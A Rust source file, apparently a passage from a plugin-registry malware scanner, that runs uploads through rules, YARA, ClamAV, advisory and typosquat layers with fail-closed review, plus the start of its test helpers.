//! One submission through every layer: the crate's rules, YARA, ClamAV, advisories, typosquats and the diff
//! against the last published version. Fail closed: a layer that cannot run leaves a record that is incomplete,
//! which the decision turns into a human review, never into a pass.
//!
//! The scanner never executes anything from the archive. Files are read as bytes, hashed, matched, and handed to
//! `clamscan` under generated names.

use std::path::PathBuf;
use std::sync::Arc;

use serde_json::Value;
use tokio::sync::Mutex;

use super::archive::{ReadLimits, for_each_file};
use super::clam::{ClamOutcome, MalwareEngine};
use super::yara::YaraEngine;
use crate::clock::{now_iso, now_unix, unix_from_iso};
use crate::model::sha256_hex;
use crate::scan::diff::{FileTable, compare, counts_as_source};
use crate::scan::osv::{self, OsvIndex};
use crate::scan::record::{
    BaselineOutcome, BaselineRef, CLAMAV_FILES, Compare, FEED_OSV, FEED_STALE_SECONDS,
    FEEDS_MANIFEST_KEY, FEEDS_SCHEMA, FeedState, FeedsManifest, Layers, SCAN_SCHEMA, ScanMessage,
    ScanPointer, ScanRecord, baseline_key, baseline_submission_key, pointer_key, scan_key,
    submission_record_key, upload_key,
};
use crate::scan::rules::{self, Class, Finding, Verdict};
use crate::scan::typosquat;
use crate::store::{ObjectStore, PublishStore, StoreError, WriteCondition, WriteError};

/// A shared record (one per sha256) is used again for another submission of the same bytes only while it is this
/// young, so signatures and advisories learned since are applied to bytes that were clean before.
pub const SHARED_RECORD_MAX_AGE_SECONDS: u64 = 12 * 3600;
/// The scan of an approved upload for the comparison, when its record cannot be used: with the scan of the new
/// upload (up to 390 s) it has to fit in the function's time (600 s), so it is stopped here and the baseline is
/// unavailable.
pub const BASELINE_SCAN_BUDGET: std::time::Duration = std::time::Duration::from_secs(150);

#[derive(Debug, thiserror::Error)]
pub enum ScanError {
    /// The message is not something this scanner wrote the way it should be: dropped, not retried.
    #[error("bad scan message: {0}")]
    BadMessage(String),
    /// Storage failed: the message is retried.
    #[error("storage: {0}")]
    Storage(String),
}

impl From<StoreError> for ScanError {
    fn from(failure: StoreError) -> Self {
        Self::Storage(failure.to_string())
    }
}

pub struct Pipeline<S, M> {
    pub store: S,
    pub malware: M,
    pub yara: YaraEngine,
    pub work_root: PathBuf,
    pub scanner_version: String,
    /// Total time the YARA rules may take over the files of one plugin.
    pub yara_budget: std::time::Duration,
    /// How long the scan of an approved upload for the comparison may take ([`BASELINE_SCAN_BUDGET`]).
    pub baseline_budget: std::time::Duration,
    osv_cache: Mutex<Option<(String, Arc<OsvIndex>)>>,
}

/// The record names the engine revision this build pins. A record with no `engine` (written before 0.7.0) or another
/// revision was made by an engine whose hashes this one does not reproduce.
fn made_by_this_engine(record: &ScanRecord) -> bool {
    record
        .engine
        .as_ref()
        .is_some_and(|engine| engine.rev == rules::ENGINE_REV)
}

impl<S: ObjectStore + PublishStore, M: MalwareEngine> Pipeline<S, M> {
    pub fn new(
        store: S,
        malware: M,
        yara: YaraEngine,
        work_root: PathBuf,
        scanner_version: String,
    ) -> Self {
        Self {
            store,
            malware,
            yara,
            work_root,
            scanner_version,
            yara_budget: std::time::Duration::from_secs(120),
            baseline_budget: BASELINE_SCAN_BUDGET,
            osv_cache: Mutex::new(None),
        }
    }

    /// Scans what the message names and stores the record. Returns the record it stored or found.
    pub async fn process(&self, message: &ScanMessage) -> Result<ScanRecord, ScanError> {
        validate(message)?;
        // This submission was scanned already (a duplicate message, a retry): that record stands.
        let own_key = submission_record_key(&message.id);
        if let Some(existing) = self.read_record(&own_key).await?
            && existing.sha256 == message.sha256
        {
            self.write_pointer(message, &own_key).await?;
            return Ok(existing);
        }
        // The same bytes were scanned for the same baseline recently, by these rules: that record stands. It is
        // never changed (written once); anything else is scanned again and kept for this submission.
        let shared_key = scan_key(&message.sha256);
        if let Some(existing) = self.read_record(&shared_key).await?
            && self.reusable(&existing, message)
        {
            self.write_pointer(message, &shared_key).await?;
            return Ok(existing);
        }
        let record = self.scan_message(message).await?;
        self.store_record(message, record).await
    }

    async fn read_record(&self, key: &str) -> Result<Option<ScanRecord>, ScanError> {
        Ok(self
            .store
            .get_tagged(key)
            .await?
            .and_then(|(bytes, _)| serde_json::from_slice::<ScanRecord>(&bytes).ok()))
    }

    /// Same bytes, same baseline, same rules and scanner, young enough, and a record that was stable.
    fn reusable(&self, existing: &ScanRecord, message: &ScanMessage) -> bool {
        let baseline_of = |outcome: &BaselineOutcome| match outcome {
            BaselineOutcome::None => Some(None),
            BaselineOutcome::Compared { name, version, .. } => {
                Some(Some((name.clone(), version.clone())))
            }
            BaselineOutcome::Unavailable { .. } => None,
        };
        let wanted = message
            .baseline
            .as_ref()
            .map(|base| (base.name.clone(), base.version.clone()));
        let age = now_unix().saturating_sub(unix_from_iso(&existing.scanned_at).unwrap_or(0));
        existing.sha256 == message.sha256
            && existing.is_stable()
            && existing.report.ruleset == rules::ruleset()
            && existing.scanner == self.scanner_version
            && baseline_of(&existing.baseline) == Some(wanted)
            // The same approved upload, not only the same name and version: an earlier message may have named
            // another (or none) for that version.
            && match (&message.baseline, &existing.baseline) {
                (None, _) => true,
                (
                    Some(wanted),
                    BaselineOutcome::Compared { approved_sha256: Some(have), .. },
                ) => *have == wanted.upload_sha256,
                _ => false,
            }
            && age < SHARED_RECORD_MAX_AGE_SECONDS
    }

    /// A record for a message that could not be scanned (the last retry): a human reviews it.
    pub async fn fail(&self, message: &ScanMessage, why: &str) -> Result<ScanRecord, ScanError> {
        validate(message)?;
        let record =
            self.empty_record(message, Some(why.to_owned()), Vec::new(), Layers::default());
        self.store_record(message, record).await
    }

    /// The record goes under the sha256 when it is stable and none is there; otherwise under the submission. Both
    /// are written once (`If-None-Match`): a record that exists is read back and stands.
    async fn store_record(
        &self,
        message: &ScanMessage,
        record: ScanRecord,
    ) -> Result<ScanRecord, ScanError> {
        let record = fit(record);
        let bytes = serde_json::to_vec(&record)
            .map_err(|failure| ScanError::Storage(failure.to_string()))?;
        let mut keys = Vec::new();
        if record.is_stable() {
            keys.push(scan_key(&message.sha256));
        }
        keys.push(submission_record_key(&message.id));
        for key in keys {
            match self
                .store
                .put(&key, bytes.clone(), WriteCondition::Absent)
                .await
            {
                Ok(()) => {
                    self.write_pointer(message, &key).await?;
                    return Ok(record);
                }
                // The shared slot is taken (older, or for another baseline): try the submission's own. The
                // submission's own is taken: a parallel scan or a retry wrote it, that one stands.
                Err(WriteError::Conflict { .. })
                    if key.starts_with("publish/scans/submissions/") =>
                {
                    if let Some(existing) = self.read_record(&key).await? {
                        self.write_pointer(message, &key).await?;
                        return Ok(existing);
                    }
                    return Err(ScanError::Storage(format!(
                        "{key} exists but cannot be read"
                    )));
                }
                Err(WriteError::Conflict { .. }) => {}
                Err(failure) => return Err(ScanError::Storage(failure.to_string())),
            }
        }
        Err(ScanError::Storage(
            "no record key accepted the scan".to_owned(),
        ))
    }

    async fn write_pointer(
        &self,
        message: &ScanMessage,
        record_key: &str,
    ) -> Result<(), ScanError> {
        let pointer = ScanPointer {
            submission: message.id.clone(),
            sha256: message.sha256.clone(),
            record_key: record_key.to_owned(),
            scanned_at: now_iso(),
        };
        let bytes = serde_json::to_vec(&pointer)
            .map_err(|failure| ScanError::Storage(failure.to_string()))?;
        match self
            .store
            .put(&pointer_key(&message.id), bytes, WriteCondition::Absent)
            .await
        {
            Ok(()) | Err(WriteError::Conflict { .. }) => Ok(()),
            Err(failure) => Err(ScanError::Storage(failure.to_string())),
        }
    }

    fn empty_record(
        &self,
        message: &ScanMessage,
        failure: Option<String>,
        feeds: Vec<FeedState>,
        layers: Layers,
    ) -> ScanRecord {
        ScanRecord::failed(
            &message.sha256,
            &message.id,
            &self.scanner_version,
            failure.as_deref().unwrap_or("the scan did not run"),
            feeds,
            layers,
        )
    }

    async fn scan_message(&self, message: &ScanMessage) -> Result<ScanRecord, ScanError> {
        let (manifest, mut notes) = self.manifest().await?;
        let feeds = feed_states(&manifest, now_unix());
        let Some(bytes) = self.store.get(&upload_key(&message.id)).await? else {
            return Ok(self.empty_record(
                message,
                Some("the upload is not in the quarantine".to_owned()),
                feeds,
                Layers::default(),
            ));
        };
        if sha256_hex(&bytes) != message.sha256 {
            return Ok(self.empty_record(
                message,
                Some("the upload does not have the sha256 the submission recorded".to_owned()),
                feeds,
                Layers::default(),
            ));
        }

        let bytes = Arc::new(bytes);
        // The last published version is scanned (or its scan found) first: its capabilities are what the upload is
        // compared with, and its report is what the engine's comparison sets the upload's report against.
        let base = self
            .baseline(message.baseline.as_ref(), &manifest, &message.id)
            .await?;
        let scan = match self
            .scan_tarball(
                &message.id,
                &bytes,
                base.approved
                    .as_ref()
                    .map(|approved| approved.capabilities.clone()),
                &manifest,
            )
            .await
        {
            Ok(scan) => scan,
            Err(why) => return Ok(self.empty_record(message, Some(why), feeds, Layers::default())),
        };
        let diff = match (&base.table, &scan.table) {
            (Some(before), Some(after)) => Some(compare(before, after)),
            _ => None,
        };
        notes.extend(scan.notes.clone());
        let mut record = ScanRecord {
            schema: SCAN_SCHEMA.to_owned(),
            sha256: message.sha256.clone(),
            submission: message.id.clone(),
            scanned_at: now_iso(),
            scanner: self.scanner_version.clone(),
            engine: Some(rules::engine_info()),
            feeds,
            layers: scan.layers,
            failure: if notes.is_empty() {
                None
            } else {
                Some(notes.join("; "))
            },
            baseline: base.outcome.clone(),
            diff,
            compare: None,
            report: scan.report,
        };
        finalize(&mut record);
        // All of the comparison or none of it. A rejected archive has no files to compare.
        // Not when this scan is not stable: with a stale feed or a layer that did not run, what is new and what is
        // inherited cannot be told apart.
        if let Some(approved) = &base.approved
            && !record.report.archive_unreadable()
            && record.is_stable()
        {
            match rules::compare(&approved.report, &approved.sha256, &record.report) {
                Ok(comparison) => {
                    record.compare = Some(Compare {
                        approved_sha256: approved.sha256.clone(),
                        comparison,
                    });
                }
                Err(why) => {
                    if let BaselineOutcome::Compared { name, version, .. } = &record.baseline {
                        record.baseline = BaselineOutcome::Unavailable {
                            name: name.clone(),
                            version: version.clone(),
                            reason: why,
                        };
                    }
                }
            }
        }
        Ok(record)
    }

    /// Every layer over one tarball: the engine's rules (against `base_caps`, the capabilities of the version it is
    /// compared with), then YARA, ClamAV, advisories and typosquats over its files. `Err` only when the engine itself
    /// failed (the record is then a failed scan); a layer that could not run says so in `notes`.
    async fn scan_tarball(
        &self,
        label: &str,
        bytes: &Arc<Vec<u8>>,
        base_caps: Option<Value>,
        manifest: &FeedsManifest,
    ) -> Result<TarballScan, String> {
        // The rules take up to their own time bound (90 seconds) and read the code on threads of their own: not on
        // a thread of the runtime that also has the function's deadline to watch.
        let mut report = rules_off_thread(Arc::clone(bytes), base_caps).await?;
        let mut notes = Vec::new();
        let mut layers = Layers::default();
        let mut table = None;
        if report.archive_unreadable() {
            // Nothing is unpacked from an archive the rules refused. It is rejected; the other layers add nothing.
            layers = Layers {
                clamav: true,
                yara: true,
                osv: true,
            };
        } else {
            let mut files: Vec<(String, Vec<u8>)> = Vec::new();
            let read = for_each_file(bytes, ReadLimits::default(), |path, data| {
                files.push((path.to_owned(), data));
            });
            match read {
                Err(why) => notes.push(why),
                Ok(skipped) => {
                    if skipped > 0 {
                        notes.push(format!("{skipped} file(s) were too big to read"));
                    }
                    layers = self
                        .layers(label, manifest, &files, &mut report.findings, &mut notes)
                        .await;
                    table = Some(
                        files
                            .iter()
                            .filter(|(path, _)| counts_as_source(path))
                            .map(|(path, data)| {
                                (path.clone(), (data.len() as u64, sha256_hex(data)))
                            })
                            .collect::<FileTable>(),
                    );
                }
            }
        }
        Ok(TarballScan {
            report,
            layers,
            notes,
            table,
        })
    }

    /// YARA, ClamAV, advisories and typosquats over the files. Each layer that cannot run says why in `notes`.
    async fn layers(
        &self,
        label: &str,
        manifest: &FeedsManifest,
        files: &[(String, Vec<u8>)],
        findings: &mut Vec<Finding>,
        notes: &mut Vec<String>,
    ) -> Layers {
        let mut yara_ran = true;
        let yara_started = std::time::Instant::now();
        for (path, data) in files {
            // One bound for all files, below the function's own timeout, so a plugin of many slow files ends in a
            // record that says so and not in a killed invocation.
            if yara_started.elapsed() > self.yara_budget {
                yara_ran = false;
                notes.push("the YARA rules did not finish within their time budget".to_owned());
                break;
            }
            match self.yara.scan(path, data) {
                Ok(found) => findings.extend(found),
                Err(why) => {
                    yara_ran = false;
                    notes.push(why);
                }
            }
        }
        let mut layers = Layers {
            yara: yara_ran,
            ..Layers::default()
        };

        let work = self
            .work_root
            .join(format!("scan-{label}-{}", std::process::id()));
        layers.clamav = match self.malware.prepare(&self.store, manifest).await {
            Err(why) => {
                notes.push(format!("ClamAV databases: {why}"));
                false
            }
            Ok(()) => match self.malware.scan(&work, files).await {
                Ok(ClamOutcome {
                    findings: found,
                    seconds,
                }) => {
                    tracing::info!(seconds, detections = found.len(), "clamscan finished");
                    findings.extend(found);
                    true
                }
                Err(why) => {
                    notes.push(why);
                    false
                }
            },
        };
        let _ = tokio::fs::remove_dir_all(&work).await;

        let find = |wanted: &str| {
            files
                .iter()
                .find(|(path, _)| path == wanted)
                .map(|(_, data)| data.as_slice())
        };
        if let Some(package_json) = find("package.json") {
            findings.extend(typosquat::findings(package_json));
        }
        // What a lockfile claims is not what `npm ci` installs: an entry that disagrees with its tarball URL is a
        // review here, and the installed tree decides it where there is one.
        if let Some(lockfile) = find("package-lock.json") {
            findings.extend(osv::lockfile_findings(lockfile));
        }
        layers.osv = match find("package-lock.json").map(osv::locked_packages) {
            None => true,
            Some(Err(why)) => {
                // The crate already blocks a lockfile of the wrong shape (`deps.*`); nothing to match here.
                tracing::info!(%why, "lockfile not matched against advisories");
                true
            }
            Some(Ok(packages)) if packages.is_empty() => true,
            Some(Ok(packages)) => match self.osv_index(manifest).await {
                Ok(index) => {
                    findings.extend(osv::findings(&index, &packages));
                    true
                }
                Err(why) => {
                    notes.push(format!("advisories: {why}"));
                    false
                }
            },
        };
        layers
    }

    async fn osv_index(&self, manifest: &FeedsManifest) -> Result<Arc<OsvIndex>, String> {
        let entry = manifest
            .entry(FEED_OSV)
            .ok_or_else(|| "the feed manifest has no advisory index".to_owned())?;
        if !entry.key.starts_with("scan-feeds/") {
            return Err(format!(
                "the feed manifest names {}, outside scan-feeds/",
                entry.key
            ));
        }
        let mut cache = self.osv_cache.lock().await;
        if let Some((sha, index)) = cache.as_ref()
            && *sha == entry.sha256
        {
            return Ok(Arc::clone(index));
        }
        let compressed = self
            .store
            .get(&entry.key)
            .await
            .map_err(|failure| failure.to_string())?
            .ok_or_else(|| "the advisory index is not in the feed store".to_owned())?;
        if sha256_hex(&compressed) != entry.sha256 {
            return Err(
                "the advisory index does not match the sha256 of the feed manifest".to_owned(),
            );
        }
        let index: OsvIndex = {
            use std::io::Read;
            let mut json = Vec::new();
            flate2::read::GzDecoder::new(compressed.as_slice())
                .take(1 << 30)
                .read_to_end(&mut json)
                .map_err(|failure| failure.to_string())?;
            serde_json::from_slice(&json).map_err(|failure| failure.to_string())?
        };
        let index = Arc::new(index);
        *cache = Some((entry.sha256.clone(), Arc::clone(&index)));
        Ok(index)
    }

    async fn manifest(&self) -> Result<(FeedsManifest, Vec<String>), ScanError> {
        match self.store.get(FEEDS_MANIFEST_KEY).await? {
            None => Ok((
                FeedsManifest::default(),
                vec!["there is no feed manifest".to_owned()],
            )),
            Some(bytes) => match serde_json::from_slice::<FeedsManifest>(&bytes) {
                Ok(manifest) if manifest.schema == FEEDS_SCHEMA => Ok((manifest, Vec::new())),
                _ => Ok((
                    FeedsManifest::default(),
                    vec!["the feed manifest is not readable".to_owned()],
                )),
            },
        }
    }

    /// The last published version, for the comparison: its report, its capabilities and its source files. What an
    /// update is compared with is the **upload** a person approved (the registry's `tarball_sha256`), which has the
    /// shape of a new submission; the canonical repack that is served adds checksums to the manifest and drops the
    /// tests, so every update would differ from it. The API found that upload's submission in the records of the
    /// publisher's account (`base.submission`, `base.upload_sha256`); the report is the record the scanner wrote for
    /// it when it was submitted (`approved_scan`). When that record is from an engine the comparison refuses (no
    /// files, old rules, a scan that did not finish) and the upload is still stored, the upload is scanned again
    /// (`rescan_of_approved_upload`: a result, not an approval), after its sha256 is checked, and written once under
    /// `publish/scans/baselines/`. When there is neither a usable record nor the upload, or the scan does not fit in
    /// its time, there is no baseline: the answer says why and a human reviews the submission without a comparison.
    async fn baseline(
        &self,
        base: Option<&BaselineRef>,
        manifest: &FeedsManifest,
        submission_id: &str,
    ) -> Result<Base, ScanError> {
        let Some(base) = base else {
            return Ok(Base {
                outcome: BaselineOutcome::None,
                approved: None,
                table: None,
            });
        };
        let unavailable = |reason: &str| Base {
            outcome: BaselineOutcome::Unavailable {
                name: base.name.clone(),
                version: base.version.clone(),
                reason: reason.to_owned(),
            },
            approved: None,
            table: None,
        };
        if base.submission.is_empty() || base.upload_sha256.is_empty() {
            return Ok(unavailable(
                "no approved upload is known for the published version (it was published before uploads were kept)",
            ));
        }
        let sha256 = &base.upload_sha256;
        let (record, record_key, source) = match self.approved_record(base).await? {
            // A record made by another engine build is not used even when the comparison would accept it: the hash of
            // a field with a number changed with PR 309, so an old record against a new scan reports a change that
            // is not one. The approved upload is scanned again (below) instead.
            Some((record, key))
                if rules::approved_usable(&record.report) && made_by_this_engine(&record) =>
            {
                (record, key, "approved_scan")
            }
            _ => {
                let shared = baseline_key(sha256, rules::ENGINE_REV);
                match self.read_record(&shared).await? {
                    Some(existing) if self.reusable_baseline(&existing, sha256) => {
                        (existing, shared, "rescan_of_approved_upload")
                    }
                    _ => {
                        let Some(bytes) = self.store.get(&upload_key(&base.submission)).await?
                        else {
                            return Ok(unavailable(
                                "the approved upload is not stored and its scan record cannot be used",
                            ));
                        };
                        if sha256_hex(&bytes) != *sha256 {
                            return Ok(unavailable(
                                "the stored upload is not the approved one (its sha256 differs)",
                            ));
                        }
                        let bytes = Arc::new(bytes);
                        let scanned = tokio::time::timeout(
                            self.baseline_budget,
                            self.scan_tarball(
                                &format!("base-{submission_id}"),
                                &bytes,
                                None,
                                manifest,
                            ),
                        )
                        .await;
                        let scan = match scanned {
                            Err(_) => {
                                return Ok(unavailable(
                                    "the approved upload could not be scanned in time",
                                ));
                            }
                            Ok(Err(why)) => return Ok(unavailable(&why)),
                            Ok(Ok(scan)) => scan,
                        };
                        if scan.report.archive_unreadable() {
                            return Ok(unavailable("the approved upload cannot be read"));
                        }
                        let mut record = ScanRecord {
                            schema: SCAN_SCHEMA.to_owned(),
                            sha256: sha256.clone(),
                            submission: submission_id.to_owned(),
                            scanned_at: now_iso(),
                            scanner: self.scanner_version.clone(),
                            engine: Some(rules::engine_info()),
                            feeds: feed_states(manifest, now_unix()),
                            layers: scan.layers,
                            failure: if scan.notes.is_empty() {
                                None
                            } else {
                                Some(scan.notes.join("; "))
                            },
                            baseline: BaselineOutcome::None,
                            diff: None,
                            compare: None,
                            report: scan.report,
                        };
                        finalize(&mut record);
                        let (record, key) =
                            self.store_baseline(record, sha256, submission_id).await?;
                        (record, key, "rescan_of_approved_upload")
                    }
                }
            }
        };
        if !rules::approved_usable(&record.report) {
            return Ok(unavailable(
                "the report of the approved version is not one the comparison can use",
            ));
        }
        let capabilities = record.report.capabilities.clone();
        // The source files, from the report's own records: nothing is read from the archive again.
        let table: FileTable = record
            .report
            .files
            .iter()
            .filter_map(|file| {
                let path = file.get("path")?.as_str()?;
                counts_as_source(path).then(|| {
                    (
                        path.to_owned(),
                        (
                            file.get("bytes").and_then(Value::as_u64).unwrap_or(0),
                            file.get("sha256")
                                .and_then(Value::as_str)
                                .unwrap_or_default()
                                .to_owned(),
                        ),
                    )
                })
            })
            .collect();
        Ok(Base {
            outcome: BaselineOutcome::Compared {
                name: base.name.clone(),
                version: base.version.clone(),
                approved_sha256: Some(sha256.clone()),
                source: Some(source.to_owned()),
                record_key: Some(record_key),
            },
            approved: Some(Approved {
                sha256: sha256.clone(),
                report: record.report,
                capabilities,
            }),
            table: Some(table),
        })
    }

    /// The record the scanner wrote when the approved upload was submitted: the one its pointer names, else the one
    /// kept under the sha256. It has to be about those bytes.
    async fn approved_record(
        &self,
        base: &BaselineRef,
    ) -> Result<Option<(ScanRecord, String)>, ScanError> {
        let mut keys = Vec::new();
        if let Some((bytes, _)) = self
            .store
            .get_tagged(&pointer_key(&base.submission))
            .await?
            && let Ok(pointer) = serde_json::from_slice::<ScanPointer>(&bytes)
        {
            // The submission and the upload the message names have to belong together: a pointer of that submission
            // to other bytes means the pair is wrong, and the scan record of those bytes is not looked for.
            if pointer.sha256 != base.upload_sha256 {
                return Ok(None);
            }
            if pointer.record_key.starts_with("publish/scans/") {
                keys.push(pointer.record_key);
            }
        }
        keys.push(scan_key(&base.upload_sha256));
        for key in keys {
            if let Some(record) = self.read_record(&key).await?
                && record.sha256 == base.upload_sha256
            {
                return Ok(Some((record, key)));
            }
        }
        Ok(None)
    }

    fn reusable_baseline(&self, existing: &ScanRecord, approved_sha256: &str) -> bool {
        let age = now_unix().saturating_sub(unix_from_iso(&existing.scanned_at).unwrap_or(0));
        existing.sha256 == approved_sha256
            && existing.is_stable()
            && existing.report.ruleset == rules::ruleset()
            && existing.scanner == self.scanner_version
            && made_by_this_engine(existing)
            && age < SHARED_RECORD_MAX_AGE_SECONDS
    }

    /// Written once: under the sha256 of the published tarball when no baseline is there, else under the
    /// submission. A record that exists stands (and is read back).
    async fn store_baseline(
        &self,
        record: ScanRecord,
        approved_sha256: &str,
        submission_id: &str,
    ) -> Result<(ScanRecord, String), ScanError> {
        let bytes = serde_json::to_vec(&record)
            .map_err(|failure| ScanError::Storage(failure.to_string()))?;
        // A scan that is not stable (a feed was stale, ClamAV was down) never takes the shared slot, which is written
        // once: it would be used by nobody and block every later one.
        let mut keys = Vec::new();
        if record.is_stable() {
            keys.push(baseline_key(approved_sha256, rules::ENGINE_REV));
        }
        keys.push(baseline_submission_key(approved_sha256, submission_id));
        for key in keys {
            match self
                .store
                .put(&key, bytes.clone(), WriteCondition::Absent)
                .await
            {
                Ok(()) => return Ok((record, key)),
                Err(WriteError::Conflict { .. })
                    if key.ends_with(&format!("-{submission_id}.json")) =>
                {
                    return match self.read_record(&key).await? {
                        Some(existing) => Ok((existing, key)),
                        None => Err(ScanError::Storage(format!(
                            "{key} exists but cannot be read"
                        ))),
                    };
                }
                Err(WriteError::Conflict { .. }) => {}
                Err(failure) => return Err(ScanError::Storage(failure.to_string())),
            }
        }
        Err(ScanError::Storage(
            "no baseline key accepted the scan".to_owned(),
        ))
    }
}

/// The review queue of graphrt-plugins reads a record of at most 8 MiB. A record with the comparison and the files of
/// thousands of long paths can be bigger: the comparison goes first, then the file records, and a record without
/// them says why and is not complete (a human reviews it).
pub const MAX_RECORD_BYTES: usize = 7 * 1024 * 1024;

fn fit(mut record: ScanRecord) -> ScanRecord {
    let size = |record: &ScanRecord| {
        serde_json::to_vec(record)
            .map(|bytes| bytes.len())
            .unwrap_or(usize::MAX)
    };
    if size(&record) <= MAX_RECORD_BYTES {
        return record;
    }
    record.compare = None;
    if size(&record) <= MAX_RECORD_BYTES {
        return record;
    }
    record.report.files.clear();
    record.report.complete = false;
    record.failure = Some(match record.failure.take() {
        Some(before) => format!("{before}; the record of the files is too large to keep"),
        None => "the record of the files is too large to keep".to_owned(),
    });
    record
}

/// What scanning one tarball gave, before it becomes a record.
struct TarballScan {
    report: rules::ScanReport,
    layers: Layers,
    notes: Vec<String>,
    table: Option<FileTable>,
}

/// The last published version as the comparison needs it.
struct Base {
    outcome: BaselineOutcome,
    approved: Option<Approved>,
    table: Option<FileTable>,
}

struct Approved {
    /// sha256 of the published tarball.
    sha256: String,
    report: rules::ScanReport,
    capabilities: Value,
}

/// The crate's scan on a blocking thread. A panic of the rules is a failed scan (a record that says so), not a
/// dead function.
async fn rules_off_thread(
    bytes: Arc<Vec<u8>>,
    baseline: Option<Value>,
) -> Result<rules::ScanReport, String> {
    tokio::task::spawn_blocking(move || rules::scan(&bytes, baseline.as_ref()))
        .await
        .map_err(|failure| format!("the plugin rules did not finish: {failure}"))
}

fn validate(message: &ScanMessage) -> Result<(), ScanError> {
    let bad = |what: &str| Err(ScanError::BadMessage(what.to_owned()));
    if message.id.is_empty()
        || message.id.len() > 40
        || !message
            .id
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-')
    {
        return bad("id");
    }
    if message.sha256.len() != 64
        || !message
            .sha256
            .bytes()
            .all(|byte| byte.is_ascii_digit() || (b'a'..=b'f').contains(&byte))
    {
        return bad("sha256");
    }
    if let Some(base) = &message.baseline {
        let name_ok = !base.name.is_empty()
            && base.name.len() <= 64
            && base
                .name
                .bytes()
                .all(|byte| byte.is_ascii_lowercase() || byte.is_ascii_digit() || byte == b'-');
        let sha_ok = |text: &str| {
            text.is_empty()
                || (text.len() == 64
                    && text
                        .bytes()
                        .all(|byte| byte.is_ascii_digit() || (b'a'..=b'f').contains(&byte)))
        };
        let submission_ok = base.submission.len() <= 40
            && base
                .submission
                .bytes()
                .all(|byte| byte.is_ascii_alphanumeric() || byte == b'-');
        if !name_ok
            || semver::Version::parse(&base.version).is_err()
            || !sha_ok(&base.upload_sha256)
            || !submission_ok
        {
            return bad("baseline");
        }
    }
    Ok(())
}

/// The state of each feed from the manifest: ClamAV is as old as its oldest database, advisories as the index.
pub fn feed_states(manifest: &FeedsManifest, now: u64) -> Vec<FeedState> {
    let state = |name: &str, entry_names: Vec<&str>| {
        let entries: Vec<_> = entry_names
            .iter()
            .filter_map(|wanted| manifest.entry(wanted))
            .collect();
        let complete = entries.len() == entry_names.len();
        let oldest = entries
            .iter()
            .filter_map(|entry| unix_from_iso(&entry.fetched_at))
            .min();
        // A time in the future (or one that cannot be read) is not a fresh feed.
        let age = oldest
            .filter(|at| *at <= now + 300)
            .map(|at| now.saturating_sub(at));
        FeedState {
            name: name.to_owned(),
            version: entries
                .iter()
                .filter_map(|entry| entry.version.clone())
                .next(),
            fetched_at: oldest.map(crate::clock::iso_from_unix),
            age_seconds: age,
            stale: !complete || age.is_none_or(|age| age > FEED_STALE_SECONDS),
        }
    };
    vec![
        state("clamav", CLAMAV_FILES.to_vec()),
        state("osv", vec![FEED_OSV]),
    ]
}

/// Folds the layers into the report: a layer that did not run or a note makes it incomplete, and the verdict is
/// computed again over all findings.
fn finalize(record: &mut ScanRecord) {
    if record.failure.is_some()
        || !(record.layers.clamav && record.layers.yara && record.layers.osv)
    {
        record.report.complete = false;
    }
    let report = &mut record.report;
    report.findings.sort_by(|left, right| {
        right
            .class
            .cmp(&left.class)
            .then_with(|| left.code.cmp(&right.code))
            .then_with(|| left.file.cmp(&right.file))
            .then_with(|| left.line.cmp(&right.line))
    });
    report.findings.dedup();
    report.reindex_files();
    report.verdict = if report
        .findings
        .iter()
        .any(|finding| finding.class == Class::Block)
    {
        Verdict::Reject
    } else if !report.complete
        || report
            .findings
            .iter()
            .any(|finding| finding.class == Class::Review)
    {
        Verdict::Review
    } else {
        Verdict::Clean
    };
}

#[cfg(test)]
mod tests {
    #![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
    //! The corpus of the design (12.1): hostile plugins are rejected or sent to a human by the rules, a clean one
    //! passes. ClamAV is replaced by a stand-in that knows the EICAR string; the real `clamscan` is exercised by
    //! the image smoke test in CI (`.github/workflows/ci.yml`).

    use std::io::Write;
    use std::path::Path;
    use std::sync::atomic::{AtomicBool, Ordering};

    use flate2::Compression;
    use flate2::write::GzEncoder;

    use super::*;
    use crate::scan::decision::{Outcome, PublisherFacts, Thresholds, decide};
    use crate::scan::engine::testing::eicar;
    use crate::scan::record::{CLAMAV_FILES, FeedEntry, FeedsManifest};
    use crate::scan::rules::testing::{
        Content, Entry, Kind, plugin_archive, plugin_with_manifest, tar_gz,
    };
    use crate::store::SharedMemoryStore;

    #[derive(Default)]
    struct FakeClam {
        down: AtomicBool,
    }

    impl MalwareEngine for FakeClam {
        async fn prepare<S: ObjectStore>(&self, _: &S, _: &FeedsManifest) -> Result<(), String> {
            Ok(())
        }
        async fn scan(&self, _: &Path, files: &[(String, Vec<u8>)]) -> Result<ClamOutcome, String> {
            if self.down.load(Ordering::SeqCst) {
                return Err("clamscan exited with Some(2)".to_owned());
            }
            let marker = eicar();
            let findings = files
                .iter()
                .filter(|(_, data)| {
                    data.windows(marker.len())
                        .any(|window| window == marker.as_slice())
                })
                .map(|(path, _)| {
                    Finding::new(
                        "malware.signature",
                        Class::Block,
                        "ClamAV signature Win.Test.EICAR_HDB-1",
                    )
                    .at(path, None)
                })
                .collect();
            Ok(ClamOutcome {
                findings,
                seconds: 0.0,
            })
        }
    }

    fn gzip(bytes: &[u8]) -> Vec<u8> {
        let mut encoder = GzEncoder::new(Vec::new(), Compression::fast());
        encoder.write_all(bytes).unwrap();
        encoder.finish().unwrap()
    }

    /// Feeds as the feeds function stores them: an advisory index and fresh (or old) ClamAV entries.
    fn seed_feeds(store: &SharedMemoryStore, index: &OsvIndex, age_seconds: u64) {
        let fetched_at = crate::clock::iso_from_unix(now_unix() - age_seconds);
        let compressed = gzip(&serde_json::to_vec(index).unwrap());
        let mut feeds = vec![FeedEntry {
            name: "osv-npm".to_owned(),
            key: "scan-feeds/osv/test-npm.json.gz".to_owned(),
            sha256: sha256_hex(&compressed),
            bytes: compressed.len() as u64,
            version: None,
            count: None,
            malicious: None,
            fetched_at: fetched_at.clone(),
        }];
        store.insert("scan-feeds/osv/test-npm.json.gz", compressed);
        for file in CLAMAV_FILES {
            feeds.push(FeedEntry {
                name: file.to_owned(),
                key: format!("scan-feeds/clamav/test/{file}"),
                sha256: "0".repeat(64),
                bytes: 0,
                version: Some("1".to_owned()),
                count: None,
                malicious: None,
                fetched_at: fetched_at.clone(),
            });
        }
        let manifest = FeedsManifest {
            schema: FEEDS_SCHEMA.to_owned(),
            updated_at: fetched_at,
            feeds,
        };
